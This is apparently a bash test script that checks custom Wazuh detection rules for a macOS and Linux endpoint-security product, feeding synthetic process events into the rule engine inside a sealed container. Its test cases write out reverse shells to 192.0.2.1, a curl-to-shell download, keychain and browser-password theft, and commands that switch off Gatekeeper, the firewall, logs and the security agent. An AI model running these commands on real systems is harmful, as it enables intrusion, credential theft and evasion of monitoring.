#!/bin/bash
# Checks the recorder rules with the real rule engine, in a throwaway container without network.
#   bash Tests/xdr/test_rules.sh [manager image]
cd "$(dirname "$0")/../.." || exit 1
C=pingfence-rule-test-$$; docker run --rm -d --name $C --network none --entrypoint sleep "${1:-pingfence-xdr/manager:4.14.10-r1}" 120 >/dev/null || exit 1
trap 'docker stop -t 1 $C >/dev/null' EXIT
docker cp Resources/stack/xdr/rules/pingfence_sensor_rules.xml $C:/tmp/rules.xml >/dev/null
docker exec -i $C bash -c 'cat > /tmp/run.py; cd /var/ossec; for b in exclusion permanent; do cp -a data_tmp/$b/var/ossec/. .; done
sed "s/FIX_CHECKSUM/aaaa/; s/SENSOR_CHECKSUM/bbbb/" /tmp/rules.xml > etc/rules/pingfence_sensor_rules.xml; chown -R wazuh:wazuh etc/rules
bin/wazuh-analysisd -t >/dev/null 2>/tmp/err || { cat /tmp/err; exit 1; }; bin/wazuh-db; bin/wazuh-analysisd; sleep 4; framework/python/bin/python3 /tmp/run.py' <<'P'
import json, socket, sys, time
def ex(command, process=None, **more): return {"event": "exec", "command": command, "process": process or command.split()[0], "signed": "apple", **more}
def linux(*a): return 'type=SYSCALL msg=audit(1700000000.123:%d): arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2 a2=3 a3=4 items=2 ppid=1 pid=2 auid=1000 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 ses=1 comm="%s" exe="/usr/bin/%s" key="audit-wazuh-c" type=EXECVE msg=audit(1700000000.123:1): argc=%d %s' % (len(a), a[0], a[0], len(a), " ".join('a%d="%s"' % x for x in enumerate(a)))
SCRIPT = "/bin/zsh -c echo wazuh-control stop; launchctl bootout system/ai.pingfence.sensor; rm -rf /Library/Ossec; tmutil disable; spctl --master-disable; log erase; rm -rf dist/Pingfence XDR.app"
CASES = [  # name, event, expected rule (0 = nothing stored)
    ("ordinary program", ex("/bin/ls -la"), 119201), ("helper program", ex("tr -d [:space:]", "/usr/bin/tr"), 0), ("xpcproxy", ex("xpcproxy com.apple.x", "/usr/libexec/xpcproxy"), 0),
    ("helper name, not from Apple", {**ex("tr -d x", "/usr/bin/tr"), "signed": "no"}, 119201), ("script that only mentions commands", ex(SCRIPT, "/bin/zsh"), 119201),
    ("the agent's own process check", ex("/bin/ps -p 342", lineage="launchd > wazuh-syscheckd > bash"), 0), ("the same command by somebody else", ex("/bin/ps -p 342", lineage="launchd > Terminal > zsh"), 119201),
    ("app folder removed", ex("rm -rf dist/Pingfence XDR.app", "/bin/rm"), 119201), ("user's own app data removed", ex("rm -rf /Users/a/Library/Application Support/PingfenceXDR/x", "/bin/rm"), 119201),
    ("container of the server", ex("docker run --rm pingfence-xdr/manager:1", "/usr/local/bin/docker"), 119201), ("recorder update", ex("launchctl kickstart -k system/ai.pingfence.sensor", "/bin/launchctl"), 119201),
    ("agent restart", ex("/bin/sh /Library/Ossec/bin/wazuh-control restart", "/bin/sh"), 119201),
    ("fix script cleans up", ex("rm -rf /Library/Ossec/pingfence/lock /Library/Ossec/pingfence/out.1", "/bin/rm"), 119201),
    ("agent file hidden behind a cleanup", ex("rm -rf /Library/Ossec/pingfence/lock /Library/Ossec/bin", "/bin/rm"), 119216),
    ("agent restarts itself", ex("rm -rf /Library/Ossec/var/start-script-lock", "/bin/rm"), 119201), ("agent folder behind the restart lock", ex("rm -rf /Library/Ossec/var/start-script-lock /Library/Ossec/bin", "/bin/rm"), 119216),
    ("agent stopped", ex("/bin/sh /Library/Ossec/bin/wazuh-control stop", "/bin/sh"), 119216), ("agent service off", ex("launchctl bootout system/com.wazuh.agent", "/bin/launchctl"), 119216),
    ("recorder off", ex("/bin/launchctl disable system/ai.pingfence.sensor", "/bin/launchctl"), 119216), ("agent killed", ex("killall -9 wazuh-agentd", "/usr/bin/killall"), 119216),
    ("recorder killed", ex("pkill -f pingfence-sensor", "/usr/bin/pkill"), 119216), ("agent removed", ex("rm -rf /Library/Ossec", "/bin/rm"), 119216),
    ("recorder removed", ex("rm -f /Library/Application Support/PingfenceXDR/pingfence-sensor", "/bin/rm"), 119216),
    ("backups off", ex("tmutil disable", "/usr/bin/tmutil"), 119217), ("Gatekeeper off", ex("/usr/sbin/spctl --master-disable", "/usr/sbin/spctl"), 119215),
    ("firewall off", ex("/usr/libexec/ApplicationFirewall/socketfilterfw --setglobalstate off"), 119215), ("log removed", ex("rm -rf /var/log/system.log", "/bin/rm"), 119218),
    ("history removed", ex("rm /Users/a/.zsh_history", "/bin/rm"), 119218), ("keychain dump", ex("security dump-keychain -d", "/usr/bin/security"), 119214),
    ("browser passwords copied", ex("cp /Users/a/Library/Application Support/Google/Chrome/Default/Login Data /tmp/x", "/bin/cp"), 119214), ("download and run", ex("bash -c curl -s http://x.example/a | sh", "/bin/bash"), 119210),
    ("port check through bash", ex("bash -c (echo > /dev/tcp/192.0.2.1/22) 2>/dev/null", "/bin/bash"), 119201), ("log line sent through bash", ex("bash -c echo hello > /dev/udp/192.0.2.1/514", "/bin/bash"), 119201),
    ("script that mentions nc", ex("grep -n nc -e /bin/sh notes.txt", "/usr/bin/grep"), 119201),
    ("reverse shell, own channel", ex("bash -c exec 5<>/dev/tcp/192.0.2.1/4444; cat <&5 | sh >&5", "/bin/bash"), 119212), ("reverse shell, plain redirect", ex("sh -i > /dev/tcp/192.0.2.1/4444 0<&1", "/bin/sh"), 119212),
    ("reverse shell, nc", ex("nc 192.0.2.1 4444 -e /bin/sh", "/usr/bin/nc"), 119212), ("reverse shell, ncat after another command", ex("sh -c id; ncat 192.0.2.1 4444 --exec /bin/bash", "/bin/sh"), 119212),
    ("reverse shell", ex("bash -c bash -i >& /dev/tcp/192.0.2.1/4444 0>&1", "/bin/bash"), 119212), ("hidden commands", ex("sh -c echo aGk= | base64 -d | sh", "/bin/sh"), 119211),
    ("quarantine removed", ex("xattr -d com.apple.quarantine /Users/a/Downloads/x", "/usr/bin/xattr"), 119221),
    ("Linux: agent stopped", linux("systemctl", "stop", "wazuh-agent"), 119251), ("Linux: agent stopped (service)", linux("service", "wazuh-agent", "stop"), 119251), ("Linux: agent killed", linux("pkill", "wazuh-agentd"), 119251),
    ("Linux: status shown", linux("systemctl", "status", "wazuh-agent"), -119251), ("Linux: reverse shell", linux("nc", "192.0.2.1", "4444", "-e", "/bin/sh"), 119250),
]
s = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM); s.connect("/var/ossec/queue/sockets/queue")
def send(e, n): s.send(f"1:/case/{n}:".encode() + (e if isinstance(e, str) else json.dumps({"sensor": e})).encode())
for n, (_, e, _) in enumerate(CASES): send(e, n); time.sleep(0.02)
for _ in range(4): send({"event": "permission", "detail": "x"}, "permission")
time.sleep(3); got = {}
for l in open("/var/ossec/logs/alerts/alerts.json"):
    a = json.loads(l)
    if a.get("location", "").startswith("/case/"): got.setdefault(a["location"][6:], []).append(int(a["rule"]["id"]))
bad = 0
for n, (name, _, want) in enumerate(CASES):
    r = got.get(str(n), []); ok = -want not in r if want < 0 else r == ([want] if want else []); bad += not ok
    if not ok: print("FAIL", name, "expected", want, "got", r)
if got.get("permission") != [119239]: bad += 1; print("FAIL waiting for access: one alert expected, got", got.get("permission"))
print(f"{len(CASES) + 1 - bad} of {len(CASES) + 1} rule checks passed"); sys.exit(bad > 0)
P
